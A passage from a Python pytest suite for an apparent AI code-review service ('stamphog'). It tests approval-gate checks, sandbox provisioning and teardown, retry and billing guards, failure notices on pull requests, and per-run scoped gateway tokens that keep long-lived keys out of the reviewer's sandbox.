                check_runs=({**_migration_risk_check([_MIGRATION]), "conclusion": "failure"},),
                expect=_NEEDS_HUMAN_FOR_DENY,
            ),
            id="attestation-check-failed",
        ),
        pytest.param(
            _GateCheckScenario(
                files=[_api_file("terraform/main.tf")],
                policy=_EXEMPT_INFRA_POLICY,
                author_teams=("team-infra",),
                expect=_NO_HUMAN_NEEDED,
            ),
            id="author-on-an-exempt-team",
        ),
        # No deny category exempts a team, so the failed lookup changes no gate.
        pytest.param(
            _GateCheckScenario(files=[_api_file("terraform/main.tf")], author_teams=None, expect=_NEEDS_HUMAN_FOR_DENY),
            id="author-teams-unreadable",
        ),
        pytest.param(
            _GateCheckScenario(
                files=[_api_file("terraform/main.tf")], policy=_EXEMPT_INFRA_POLICY, author_teams=None, expect=None
            ),
            id="author-teams-unreadable-under-a-team-exemption",
        ),
        # The manifest scripts scan needs git, and in the sandbox it can still add a deny.
        pytest.param(
            _GateCheckScenario(files=[_api_file("package.json")], expect=None),
            id="dependency-manifest-without-its-lockfile",
        ),
        pytest.param(
            _GateCheckScenario(
                files=[_big_api_file("lib/big.py", 1300)],
                pr_changes=_GATE_CHECK_BOT_PR,
                policy=_ADMITS_RENOVATE_POLICY,
                expect=ApprovalGateCheck(needs_human=True, failed_gates=("size",)),
            ),
            id="bot-the-policy-admits",
        ),
        pytest.param(
            _GateCheckScenario(files=[_big_api_file("lib/big.py", 1300)], pr_changes=_GATE_CHECK_BOT_PR, expect=None),
            id="bot-the-policy-does-not-admit",
        ),
        pytest.param(
            _GateCheckScenario(
                files=[{**_api_file("src/new.py"), "status": "renamed", "previous_filename": "src/old.py"}],
                expect=None,
            ),
            id="renamed-file",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), pr_changes={"changed_files": 3000}, expect=None),
            id="file-list-truncated",
        ),
        pytest.param(
            _GateCheckScenario(
                files=_pr_files(), pr_changes={"head": {"sha": "sha-newer", "ref": "feat/pr-120"}}, expect=None
            ),
            id="head-moved",
        ),
        pytest.param(
            _GateCheckScenario(files=[_big_api_file("sym/big.py", 1300)], expect=None),
            id="folder-file-unreadable",
        ),
        pytest.param(
            _GateCheckScenario(files=[_api_file("terraform/main.tf")], check_runs_unreadable=True, expect=None),
            id="github-error",
        ),
        pytest.param(
            _GateCheckScenario(files=[_api_file("terraform/main.tf")], check_runs_late=True, expect=None),
            id="read-past-the-deadline",
        ),
        pytest.param(
            _GateCheckScenario(files=[_api_file("terraform/main.tf")], shed_batch=True, expect=None),
            id="reads-shed-by-the-egress-limiter",
        ),
        pytest.param(
            _GateCheckScenario(files=[_api_file("terraform/main.tf")], engine_breaks=True, expect=None),
            id="engine-error",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), asked_repository=REPO.upper(), expect=_NO_HUMAN_NEEDED),
            id="repository-name-in-another-case",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), config_changes={"repository": "acme/other"}, expect=None),
            id="no-repo-config",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), config_changes={"enabled": False}, expect=None),
            id="repo-config-disabled",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), config_changes={"installation_id": ""}, expect=None),
            id="repo-config-not-bound-to-an-installation",
        ),
        pytest.param(
            _GateCheckScenario(files=_pr_files(), config_changes={"connected_by_user_id": None}, expect=None),
            id="repo-config-without-a-connecting-user",
        ),
    ],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_the_approval_gate_check_answers_with_the_engine_pre_check(
    team, stamphog_chain: StamphogChain, scenario: _GateCheckScenario
) -> None:
    # The engine's pre-check runs in a real child process, on the context the check reads through the GitHub fake.
    repo_config = _repo_config(team.id)
    if scenario.config_changes:
        StamphogRepoConfig.objects.for_team(team.id).filter(id=repo_config.id).update(**scenario.config_changes)
    recorder = stamphog_chain.recorder
    pr_object = {
        **_pr_object(_GATE_CHECK_PR, _GATE_CHECK_AUTHOR, _GATE_CHECK_HEAD),
        "changed_files": len(scenario.files),
        **(scenario.pr_changes or {}),
    }
    recorder.register_pr(REPO, _GATE_CHECK_PR, pr_object, scenario.files)
    recorder.pr_reviews[(REPO, _GATE_CHECK_PR)] = list(scenario.reviews)
    recorder.check_runs[(REPO, _GATE_CHECK_HEAD)] = list(scenario.check_runs)
    recorder.policy_files[".stamphog/policy.yml"] = scenario.policy
    recorder.repo_files[(REPO, "src/AGENT_APPROVALS.md")] = _LIFTING_FOLDER_FILE
    recorder.repo_symlinks[(REPO, "sym/AGENT_APPROVALS.md")] = "../../shared/policy.md"
    if scenario.author_teams is None:
        recorder.team_lookup_refused = True
    else:
        recorder.teams_by_login[_GATE_CHECK_AUTHOR] = list(scenario.author_teams)
    recorder.shed_batch = scenario.shed_batch
    release_check_runs = threading.Event()

    def check_runs_after_release(*_args: Any, **_kwargs: Any) -> list[dict]:
        release_check_runs.wait(timeout=10)
        return []

    try:
        with (
            patch.object(StamphogGitHubClient, "get_check_runs", side_effect=_UNREADABLE)
            if scenario.check_runs_unreadable
            else nullcontext(),
            patch.object(StamphogGitHubClient, "get_check_runs", side_effect=check_runs_after_release)
            if scenario.check_runs_late
            else nullcontext(),
            patch.object(approval_gates, "_READ_DEADLINE_SECONDS", 0) if scenario.check_runs_late else nullcontext(),
            patch.object(approval_gates, "run_engine_pregate", side_effect=EnginePregateError("exited with code 1"))
            if scenario.engine_breaks
            else nullcontext(),
        ):
            answer = check_approval_gates(
                team_id=team.id,
                repository=scenario.asked_repository,
                pr_number=_GATE_CHECK_PR,
                head_sha=_GATE_CHECK_HEAD,
            )
    finally:
        release_check_runs.set()

    assert answer == scenario.expect
    assert recorder.github_writes == []
    # No read can start without the installation token, so only its mint may skip the sheddable lane.
    read_lanes = {priority for path, priority in recorder.request_priorities if not path.endswith("/access_tokens")}
    assert read_lanes <= {Priority.BATCH}


@pytest.mark.parametrize("teardown", ["raises", "hangs"])
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_sandbox_teardown_does_not_hold_up_a_completed_review(
    team, stamphog_chain: StamphogChain, teardown: str
) -> None:
    # Teardown runs after a successful review. An exception from it would replace the success and
    # mark the run FAILED, and waiting on it would hold the verdict back until the provider is done.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha109a"
    recorder.register_pr(REPO, 109, _pr_object(109, author, head_sha), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"
    blocker = threading.Event()
    if teardown == "raises":
        stamphog_chain.sandbox_class.destroy_error = RuntimeError("sandbox teardown blew up")
    else:
        stamphog_chain.sandbox_class.destroy_blocker = blocker

    try:
        status = stamphog_chain.post_webhook(_opened_event(109, author, head_sha), delivery_id=str(uuid.uuid4()))
        if teardown == "hangs":
            assert not stamphog_chain.sandbox_class.destroy_returned
    finally:
        blocker.set()
    assert status == 202

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.COMPLETED
    assert run.verdict == ReviewVerdict.APPROVED
    assert any(w["kind"] == "approve_review" for w in recorder.github_writes)


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_failure_once_the_sandbox_exists_is_not_retried(team, stamphog_chain: StamphogChain) -> None:
    # Provisioning the box is the first paid step, so a failure from there on must reach Temporal as
    # SandboxPhaseError. Without the marker SANDBOX_RETRY_POLICY would run the reviewer agent again
    # and bill a second time for one review.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha110a"
    recorder.register_pr(REPO, 110, _pr_object(110, author, head_sha), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"
    stamphog_chain.sandbox_class.create_error = RuntimeError("modal refused the box")

    status = stamphog_chain.post_webhook(_opened_event(110, author, head_sha), delivery_id=str(uuid.uuid4()))
    assert status == 202

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    # The record names the marker and the type, and nothing from the sandbox. Anyone with
    # code_review_approval:read can read run.error, and this phase reads an untrusted PR head.
    assert run.error == "SandboxPhaseError: the sandbox phase failed with RuntimeError"
    assert "modal refused the box" not in (run.error or "")
    # The marker only saves a run from a second bill while the policy excludes it and retries the rest.
    assert SANDBOX_RETRY_POLICY.maximum_attempts > 1
    assert SandboxPhaseError.__name__ in (SANDBOX_RETRY_POLICY.non_retryable_error_types or [])


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_head_that_moved_before_the_fetch_supersedes_the_run_quietly(team, stamphog_chain: StamphogChain) -> None:
    # The push that moved the head queues the review of the new head. A failure notice would ask the
    # author to push again, and a failure event would count a routine race as breakage.
    repo_config = _repo_config(team.id)
    repo_config.routing_mode = RoutingMode.FALLBACK
    repo_config.save()
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha119a"
    recorder.register_pr(REPO, 119, _pr_object(119, author, head_sha), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"
    stamphog_chain.sandbox_class.head_fetch_exit_code = activities._HEAD_MOVED_EXIT_CODE

    capture_fn = MagicMock()
    with (
        patch("products.stamphog.backend.temporal.activities.ph_scoped_capture") as mock_capture_cm,
        patch(ROUTING_AFTER_VERDICT_DELAY) as routing_delay,
    ):
        mock_capture_cm.return_value.__enter__.return_value = capture_fn
        mock_capture_cm.return_value.__exit__.return_value = False
        stamphog_chain.post_webhook(_opened_event(119, author, head_sha), delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.SUPERSEDED
    # In label mode no review of the new head may come, so FALLBACK routing decides on the live head.
    assert routing_delay.call_args.kwargs["outcome"] == "failed"
    assert [w for w in recorder.github_writes if w["kind"] == "comment_review"] == []
    assert "stamphog_review_failed" not in [c.kwargs.get("event") for c in capture_fn.call_args_list]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_second_attempt_never_provisions_a_second_sandbox(team, stamphog_chain: StamphogChain) -> None:
    # Temporal enforces the start-to-close timeout itself and retries a lost worker, and neither path
    # raises anything the SandboxPhaseError marker can catch. Only the run-level stamp stops such a
    # retry from provisioning a second box and billing a second reviewer agent.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    author, head_sha = "devex-dev", "sha111a"
    recorder.register_pr(REPO, 111, _pr_object(111, author, head_sha), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"
    stamphog_chain.sandbox_class.create_error = RuntimeError("modal refused the box")

    stamphog_chain.post_webhook(_opened_event(111, author, head_sha), delivery_id=str(uuid.uuid4()))
    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert len(stamphog_chain.sandbox_class.created_configs) == 1

    # Clearing the scripted failure is what makes this prove the stamp: a second attempt would
    # otherwise provision successfully and run the reviewer again. A real retry comes before the
    # workflow marks the run failed, so the run is still reviewing when it starts.
    stamphog_chain.sandbox_class.create_error = None
    ReviewRun.objects.for_team(team.id).filter(id=run.id).update(status=ReviewRunStatus.REVIEWING)
    with pytest.raises(SandboxPhaseError):
        _run_activity(run_review_in_sandbox, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))
    assert len(stamphog_chain.sandbox_class.created_configs) == 1


def test_malformed_repo_policy_keeps_the_parser_text_out_of_the_error() -> None:
    # PyYAML names the bad tag on its first line, and run.error keeps that line. Anyone with
    # code_review_approval:read can read it without access to the repository the policy file comes from.
    with pytest.raises(RuntimeError) as raised:
        checked_repo_policy_yaml("acme/widgets", "!a-private-internal-tag {}\n")

    assert "a-private-internal-tag" not in str(raised.value)
    assert ".stamphog/policy.yml" in str(raised.value)


@pytest.mark.parametrize(
    "review_mode,self_driving,silent",
    [
        (ReviewMode.LABEL, False, False),
        (ReviewMode.ALL, False, False),
        (ReviewMode.LABEL, True, False),
        (ReviewMode.LABEL, False, True),
    ],
    ids=["label_mode", "all_mode", "self_driving", "silent_posts_nothing"],
)
@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_failed_run_says_so_on_the_pull_request(
    team, stamphog_chain: StamphogChain, review_mode: ReviewMode, self_driving: bool, silent: bool
) -> None:
    # A failure keeps the trigger label, so the per-PR cooldown rejects a re-added one and a
    # self-driving run ignores labels. A push is the only route that starts a run in every mode.
    repo_config = _repo_config(team.id)
    repo_config.review_mode = review_mode
    repo_config.save()
    head_sha = "sha-failed"
    stamphog_chain.recorder.register_pr(REPO, 114, _pr_object(114, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=114, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha=head_sha,
        status=ReviewRunStatus.REVIEWING,
        output=({"inbox_review": True} if self_driving else {})
        | ({"review_trigger": "reviewhog_clean"} if silent else {}),
    )

    for _attempt in range(2 if silent else 1):
        # A retry finds the run FAILED and posts an owed notice, so a silent run is checked across two.
        _run_activity(
            mark_review_failed,
            MarkReviewFailedInput(str(run.id), team.id, "SandboxPhaseError: modal refused the box"),
        )

    notices = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "comment_review"]
    if silent:
        assert notices == []
        return
    assert len(notices) == 1
    body = notices[0]["body"]["body"]
    assert body.startswith("**The review did not complete.**")
    assert "Push a new commit to try again." in body
    assert "label" not in body  # the cooldown makes a relabel the one route that can do nothing
    # The cause belongs on the run and in the worker logs, never on a public pull request.
    assert "modal refused the box" not in body


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_superseded_run_posts_no_failure_notice(team, stamphog_chain: StamphogChain) -> None:
    # A superseded run must stay quiet: its replacement holds the same head. Two guards give that,
    # the terminal-status return this case reaches and the marked_failed gate. Driving the race
    # between them needs a mocked load, so this pins the outcome they share.
    repo_config = _repo_config(team.id)
    head_sha = "sha-superseded"
    stamphog_chain.recorder.register_pr(REPO, 115, _pr_object(115, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=115, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.SUPERSEDED
    )

    _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "RuntimeError: worker lost"))

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.SUPERSEDED  # the terminal guard held
    assert [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "comment_review"] == []


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_no_failure_notice_once_a_newer_run_holds_the_same_head(team, stamphog_chain: StamphogChain) -> None:
    # `reopened` does not move the head, and supersession skips terminal states, so a replacement
    # can hold the same head. That replacement can approve the commit this notice calls unreviewed.
    repo_config = _repo_config(team.id)
    head_sha = "sha-reopened"
    stamphog_chain.recorder.register_pr(REPO, 118, _pr_object(118, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=118, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.REVIEWING
    )
    ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.QUEUED
    )

    _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "RuntimeError: worker lost"))

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.FAILED  # the run still records its own outcome
    assert [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "comment_review"] == []


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_notice_github_error_fails_the_activity_so_temporal_retries(team, stamphog_chain: StamphogChain) -> None:
    # A hidden error completes the activity, so Temporal does not retry and the PR keeps no notice.
    # A rate limit does this. The FAILED update is committed, so raising cannot undo it.
    repo_config = _repo_config(team.id)
    head_sha = "sha-notice-error"
    stamphog_chain.recorder.register_pr(REPO, 117, _pr_object(117, "devex-dev", head_sha))
    stamphog_chain.recorder.comment_review_side_effect = GitHubRateLimitError("secondary rate limit")
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=117, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.REVIEWING
    )

    with pytest.raises(GitHubRateLimitError):
        _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "RuntimeError: worker lost"))

    run.refresh_from_db()
    assert run.status == ReviewRunStatus.FAILED  # committed before the post, so the raise leaves it


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_a_retry_finishes_a_notice_the_previous_attempt_never_posted(team, stamphog_chain: StamphogChain) -> None:
    # The activity marks the run FAILED, removes its reaction, sweeps GitHub, then posts. An attempt
    # that dies in that window leaves a FAILED run with no notice, and the retry finds it terminal.
    repo_config = _repo_config(team.id)
    head_sha = "sha-resumed"
    stamphog_chain.recorder.register_pr(REPO, 116, _pr_object(116, "devex-dev", head_sha))
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=116, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha=head_sha, status=ReviewRunStatus.FAILED
    )

    _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "RuntimeError: worker lost"))

    notices = [w for w in stamphog_chain.recorder.github_writes if w["kind"] == "comment_review"]
    assert len(notices) == 1
    assert notices[0]["body"]["body"].startswith("**The review did not complete.**")

    # And only once: the recorded review id makes a further retry a no-op.
    _run_activity(mark_review_failed, MarkReviewFailedInput(str(run.id), team.id, "RuntimeError: worker lost"))
    assert len([w for w in stamphog_chain.recorder.github_writes if w["kind"] == "comment_review"]) == 1


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_hosted_review_fails_closed_without_connecting_user(team, stamphog_chain: StamphogChain) -> None:
    # A repo whose installation was never synced has no identity to mint sandbox credentials
    # under — the run must fail, not fall back to a shared long-lived key.
    config = _repo_config(team.id)
    config.connected_by_user_id = None
    config.save(update_fields=["connected_by_user_id"])
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 111, _pr_object(111, "devex-dev", "sha111a"), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"

    stamphog_chain.post_webhook(_opened_event(111, "devex-dev", "sha111a"), delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "connecting user" in (run.error or "")


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_failed_run_still_dismisses_the_stale_approval_first(team, stamphog_chain: StamphogChain) -> None:
    # Dismissal runs first in the workflow, so even a run that fails before reaching the sandbox
    # (here: no connecting user to mint credentials) must have already retracted the earlier head's
    # approval — a failure window must never leave a stale approval satisfying required reviews.
    repo_config = _repo_config(team.id)
    repo_config.connected_by_user_id = None
    repo_config.save(update_fields=["connected_by_user_id"])
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=113, author_login="devex-dev"
    )
    prior = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id,
        pull_request=pull_request,
        head_sha="sha-old",
        status=ReviewRunStatus.COMPLETED,
        verdict=ReviewVerdict.APPROVED,
        posted_review_id=777,
    )
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 113, _pr_object(113, "devex-dev", "sha113b"), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"

    stamphog_chain.post_webhook(_synchronize_event(113, "devex-dev", "sha113b"), delivery_id=str(uuid.uuid4()))

    current = ReviewRun.objects.for_team(team.id).filter(pull_request=pull_request).latest("created_at")
    assert current.status == ReviewRunStatus.FAILED
    prior.refresh_from_db()
    assert prior.approval_dismissed_at is not None
    dismissals = [w for w in recorder.github_writes if w["kind"] == "dismiss_review"]
    assert [w["review_id"] for w in dismissals] == [777]
    minimized = [w for w in recorder.github_writes if w["kind"] == "minimize_review"]
    assert [w["node_id"] for w in minimized] == ["PRR_777"]
    assert "classifier: OUTDATED" in minimized[0]["query"]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_signal_review_started_posts_eyes_and_persists_reaction_id(team, stamphog_chain: StamphogChain) -> None:
    # The moment a run commits to reviewing, it should show the same "review in flight" 👀 signal
    # STAMPHOG_TRUSTED_REACTOR_BOTS reads off other reviewer bots — and the reaction id must be
    # persisted so the terminal activities can find and remove it again.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=141, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha141a", status=ReviewRunStatus.QUEUED
    )

    _run_activity(activities.signal_review_started, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id))

    additions = [w for w in recorder.github_writes if w["kind"] == "add_reaction"]
    assert len(additions) == 1
    assert additions[0]["content"] == "eyes"
    run.refresh_from_db()
    assert run.output["own_eyes_reaction_id"] == additions[0]["id"]


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_signal_review_started_reaction_failure_does_not_fail_the_activity(team, stamphog_chain: StamphogChain) -> None:
    # add_pr_reaction is deliberately the one fail-open call on this client (see its docstring): a
    # GitHub hiccup posting the cosmetic 👀 must never fail or retry the review run itself.
    repo_config = _repo_config(team.id)
    recorder = stamphog_chain.recorder
    recorder.reaction_response_override = fakes.FakeResponse(500, text="rate limited")
    pull_request = PullRequest.objects.for_team(team.id).create(
        team_id=team.id, repo_config=repo_config, pr_number=142, author_login="devex-dev"
    )
    run = ReviewRun.objects.for_team(team.id).create(
        team_id=team.id, pull_request=pull_request, head_sha="sha142a", status=ReviewRunStatus.QUEUED
    )

    result = _run_activity(
        activities.signal_review_started, StamphogReviewInput(review_run_id=str(run.id), team_id=team.id)
    )

    assert result == {"reaction_id": None}
    run.refresh_from_db()
    assert run.output["own_eyes_reaction_id"] is None
    assert run.status == ReviewRunStatus.QUEUED  # the activity neither raised nor marked the run failed


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_hosted_review_fails_closed_without_gateway_instead_of_anthropic_fallback(
    team, stamphog_chain: StamphogChain
) -> None:
    # With no gateway configured the run must fail — never ship the org-wide Anthropic key from
    # the worker env into the sandbox as a fallback.
    _repo_config(team.id)
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, 112, _pr_object(112, "devex-dev", "sha112a"), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"

    with (
        override_settings(AI_GATEWAY_URL="", AI_GATEWAY_API_KEY=""),
        patch.dict(os.environ, {"ANTHROPIC_API_KEY": "sk-ant-worker-secret"}),
    ):
        stamphog_chain.post_webhook(_opened_event(112, "devex-dev", "sha112a"), delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "gateway" in (run.error or "").lower()
    assert not stamphog_chain.sandbox_class.created_configs  # no sandbox was ever provisioned
    # Nothing was paid for, so this failure must stay retryable: SANDBOX_RETRY_POLICY gives another
    # attempt to every type except SandboxPhaseError.
    assert not (run.error or "").startswith("SandboxPhaseError")


_GO_GATEWAY_SETTINGS = {"AI_GATEWAY_URL": "https://ai-gateway.test/v1", "AI_GATEWAY_API_KEY": "phs_stamphog_mint"}


def _mint_response(
    status_code: int, payload: dict | None = None, text: str = "", headers: dict | None = None
) -> MagicMock:
    response = MagicMock()
    response.status_code = status_code
    response.json.return_value = payload if payload is not None else {}
    response.text = text
    response.headers = headers or {}
    return response


def _assert_no_review_ran(stamphog_chain: StamphogChain) -> None:
    # The sandbox starts beside the context fetch, so it can exist. The reviewer must not have run,
    # and the workflow must have torn the unused sandbox down.
    assert not any("review_local.py" in command for command in stamphog_chain.sandbox_class.executed_commands)
    assert stamphog_chain.sandbox_class.destroy_returned


def _register_review(stamphog_chain: StamphogChain, number: int, head_sha: str) -> dict:
    recorder = stamphog_chain.recorder
    recorder.register_pr(REPO, number, _pr_object(number, "devex-dev", head_sha), _pr_files())
    recorder.policy_files[".stamphog/policy.yml"] = "version: 1\n"
    return _opened_event(number, "devex-dev", head_sha)


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_sandbox_gets_a_scoped_gateway_token_when_the_go_gateway_is_configured(
    team, user, stamphog_chain: StamphogChain
) -> None:
    # With the Go ai-gateway configured, the sandbox credential is a per-run phe_ minted with the
    # worker's phs_ and pinned to the stamphog product and the customer team. The phs_ never enters
    # the sandbox, no OAuth token is minted, and egress follows the URL the sandbox was handed.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 113, "sha113a")
    minted = {"token": "phe_run", "expires_at": "2026-09-02T00:00:00Z", "cap_usd": "5"}
    mint = MagicMock(return_value=_mint_response(201, minted))

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.dict(os.environ, {"ANTHROPIC_API_KEY": "sk-ant-worker-secret"}),
        patch.object(activities.requests, "post", mint),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    config = stamphog_chain.sandbox_class.created_configs[0]
    env = config.environment_variables
    assert env["AI_GATEWAY_URL"] == "https://ai-gateway.test/v1"
    # The phe_ is minted after the sandbox exists. It arrives as a file the reviewer command reads,
    # so it is in no creation env and no command line.
    assert (STAMPHOG_SANDBOX_GATEWAY_TOKEN_PATH, b"phe_run") in stamphog_chain.sandbox_writes
    assert not any("phe_run" in command for command in stamphog_chain.sandbox_class.executed_commands)
    # Nothing long-lived crosses into the sandbox: not the worker's phs_, not an Anthropic key, and
    # no key outside the documented set (a widened passthrough goes red here).
    assert "phs_stamphog_mint" not in env.values()
    assert "ANTHROPIC_API_KEY" not in env
    assert set(env) <= {
        "STAMPHOG_REPO_DIR",
        "AI_GATEWAY_URL",
        "POSTHOG_API_KEY",
        "POSTHOG_HOST",
        "STAMPHOG_EXTRA_PROPERTIES",
        "STAMPHOG_REVIEWER_ENGINE",
        *NETWORK_RESTRICTED_AGENT_ENV,
    }
    assert all(env[name] == "1" for name in NETWORK_RESTRICTED_AGENT_ENV)
    assert not OAuthAccessToken.objects.filter(user_id=user.id).exists()

    mint_call, revoke_call = mint.call_args_list
    assert mint_call.args == ("https://ai-gateway.test/v1/tokens",)
    assert mint_call.kwargs["headers"] == {"Authorization": "Bearer phs_stamphog_mint"}
    assert mint_call.kwargs["timeout"] == 3
    assert user.distinct_id  # the acting identity rides on the token
    assert mint_call.kwargs["json"] == {
        "cap_usd": "5",
        "ttl_seconds": 3600,
        "product": "aio_stamphog",
        "obo": str(team.id),
        "user": user.distinct_id,
    }
    # The token dies with its run: a best-effort revoke follows the reviewer.
    assert revoke_call.args == ("https://ai-gateway.test/v1/tokens/revoke",)
    assert revoke_call.kwargs["json"] == {"token": "phe_run"}
    assert revoke_call.kwargs["headers"] == {"Authorization": "Bearer phs_stamphog_mint"}
    assert "ai-gateway.test" in config.outbound_domain_allowlist
    assert "github.com" in config.outbound_domain_allowlist


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_hosted_review_fails_closed_when_the_scoped_token_mint_fails(team, stamphog_chain: StamphogChain) -> None:
    # A mint outage is retried with backoff and then fails the run: no sandbox, never a shared-key
    # fallback.
    # Nothing was paid for, so the failure stays retryable (not SandboxPhaseError).
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 114, "sha114a")
    mint = MagicMock(return_value=_mint_response(503, text="upstream unavailable"))

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.object(activities.requests, "post", mint),
        patch.object(activities.time, "sleep"),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.FAILED
    assert "gateway" in (run.error or "").lower()
    assert "HTTP 503" in (run.error or "")
    assert mint.call_count == gateway_tokens.MINT_ATTEMPTS
    _assert_no_review_ran(stamphog_chain)
    assert not (run.error or "").startswith("SandboxPhaseError")


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_scoped_token_mint_waits_out_a_rate_limit_and_obeys_retry_after(team, stamphog_chain: StamphogChain) -> None:
    # A rate-limited mint must not cost the review. The mint costs nothing, so it waits as long as the
    # gateway asked and then keeps trying, and only a burst longer than every attempt fails the run.
    _repo_config(team.id)
    event = _register_review(stamphog_chain, 123, "sha123a")
    mint = MagicMock(
        side_effect=[
            _mint_response(429, text="slow down", headers={"Retry-After": "7"}),
            _mint_response(429, text="slow down"),
            _mint_response(201, {"token": "phe_run"}),
            _mint_response(200, {"revoked": True}),
        ]
    )
    sleeps: list[float] = []

    with (
        override_settings(**_GO_GATEWAY_SETTINGS),
        patch.object(activities.requests, "post", mint),
        patch.object(activities.time, "sleep", side_effect=sleeps.append),
    ):
        stamphog_chain.post_webhook(event, delivery_id=str(uuid.uuid4()))

    run = ReviewRun.objects.for_team(team.id).latest("created_at")
    assert run.status == ReviewRunStatus.COMPLETED
    assert (STAMPHOG_SANDBOX_GATEWAY_TOKEN_PATH, b"phe_run") in stamphog_chain.sandbox_writes
    # The header wins the first wait; the second grows on its own, jittered but bounded.
    assert sleeps[0] == 7.0
    assert 2.0 <= sleeps[1] <= 2.5


@pytest.mark.django_db(databases=PRODUCT_DATABASES)
def test_scoped_token_mint_does_not_retry_a_credential_rejection(team, stamphog_chain: StamphogChain) -> None:
